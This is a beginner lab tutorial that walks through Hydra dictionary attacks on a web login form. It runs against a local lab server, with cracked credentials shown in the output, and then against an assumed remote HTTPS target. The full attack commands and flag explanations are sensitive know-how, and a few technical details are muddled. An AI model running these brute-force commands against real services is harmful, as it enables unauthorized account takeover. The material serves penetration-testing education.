# ==CyberSecurity-Labs-for-Beginners==

### #> <u>Using Hydra to Crack Passwords</u> =>

After each attempt, you'll receive an "Invalid username or password" message. This generic response is intentional - it doesn't tell you whether the username exists or if just the password was wrong. This is called "**security through obscurity**" and helps prevent attackers from gathering information about valid accounts.

Notice that you can keep trying different combinations without any restrictions. In production systems, security measures like **account lockouts** or **CAPTCHAs** would typically be implemented after several failed attempts to prevent automated attacks. The absence of these protections in our lab environment makes it suitable for demonstrating brute-force techniques.

It's important to know that **brute-force attacks** work by systematically trying all possible password combinations until the correct one is found. Using **pre-compiled password lists** makes this process much faster.

In real-world scenarios, attackers often use **extensive lists of passwords from past data breaches**. These lists contain millions of passwords that were exposed in security incidents.

By using a list like this, an attacker can greatly speed up their brute-force attack. Instead of trying every possible combination of characters (which could take years), they start with the most likely passwords, significantly increasing their chances of quick success. In cybersecurity, we call this a "**dictionary attack**" - a smarter version of brute-forcing that uses known passwords rather than random guesses.

Let's set up Hydra, the tool we'll use to automate our brute-force attack simulation. **Hydra is a powerful password-cracking tool that helps security professionals test the strength of passwords by systematically trying different combinations.**

```input-setup
> cd ~/project
> echo -e "admin\nuser\nroot" > ~/project/usernames.txt
```

```
- echo prints text to the terminal.
- -e enables interpretation of special characters such as \n.
- \n means “start a new line,”
- redirects the output into a file instead of displaying it on the screen.
- ~/project/usernames.txt is the file where the text is saved.
- If the file already exists, > replaces its existing contents.

```

```input-setup
> cat ~/project/usernames.txt
```

```hydra-installation
> sudo apt-get update
> sudo apt-get install hydra -y
```

Hydra works by taking lists of potential usernames and passwords, then attempting to authenticate with each combination against a target service. It supports many protocols including HTTP, FTP, SSH, and more. The tool is particularly useful for penetration testers to identify weak passwords in a system.

```hydra-initialization

> hydra -L ~/project/usernames.txt -P ~/project/500-worst-passwords.txt localhost -s 8080 http-post-form "/:username=^USER^&password=^PASS^:Invalid username or password" -o ~/project/hydra_results.txt
```

```
- hydra: This is the command to start the Hydra tool.
- -L ~/project/usernames.txt: Specifies the file containing potential usernames to try.
- -P ~/project/500-worst-passwords.txt: Points to the file with common passwords we'll test against each username.
- localhost -s 8080: The target web server address (localhost) and port (8080) we're testing.
- "/:username=^USER^&password=^PASS^:Invalid username or password": This tells Hydra:
- The login page URL (/)
- How the login form fields are named (username and password)
- What the error message looks like when login fails
- -o ~/project/hydra_results.txt: Saves all successful attempts to this output file.
```

```ouput-setup
> cat ~/project/hydra_results.txt
```

```output

# Hydra v9.2 run at 2026-08-27 06:40:34 on localhost http-post-form (hydra -L /home/labex/project/usernames.txt -P /home/labex/project/500-worst-passwords.txt -s 8080 -o /home/labex/project/hydra_results.txt localhost http-post-form /:username=^USER^&password=^PASS^:Invalid username or password) 
[8080][http-post-form] host: localhost   login: admin   password: password
[8080][http-post-form] host: localhost   login: user   password: abc123
```

Successful logins will appear as lines like "login: [username] password: [password] found". These represent credentials that would grant access to the system.

---
### #> <u>Cracking a Specific User Password</u> =>>

> [!ASSUMPTION]

Assuming a target web application located at `[https://app.example.com:8443/login.php]

```
hydra -L ~/project/usernames.txt -P ~/project/passwords.txt app.example.com -s 8443 https-post-form "/login.php:user=^USER^&pass=^PASS^:Login failed:F=404" -o ~/project/hydra_results.txt
```

**1.1. Specify Target & Credentials:**Target domain and wordlists.
- **`hydra`**: Invokes the login testing tool.
- **`-L ~/project/usernames.txt`**: Loads the list of target usernames.
- **`-P ~/project/passwords.txt`**: Loads the list of candidate passwords.
- **`app.example.com`**: The domain name (or IP address) of the remote target server instead of `localhost`.
    
**2.2. Define Port & Security Protocol:**Custom SSL/TLS port setup.
- **`-s 8443`**: Connects via port **8443** (commonly used for alternative HTTPS services) instead of standard web ports (80/443).
- **`https-post-form`**: Uses the **HTTPS** module (enabling TLS/SSL encryption) rather than plain HTTP (`http-post-form`).
    
**3.3. Form & Response Parameters:**URL path, request payload, and failure condition.
- **`/login.php`**: The precise path on the remote web server handling login requests.
- **`user=^USER^&pass=^PASS^`**: The form parameters. `user` and `pass` reflect the actual HTML form field names on the target site. `^USER^` and `^PASS^` act as dynamic placeholders.
- **`:Login failed`**: The text on the page indicating an unsuccessful attempt. If the HTTP response does _not_ contain this text, Hydra registers a successful hit.
    
**4.4. Log Output:**Save discoveries.
- **`-o ~/project/hydra_results.txt`**: Writes any discovered valid credentials to a local text file.

---
### #>
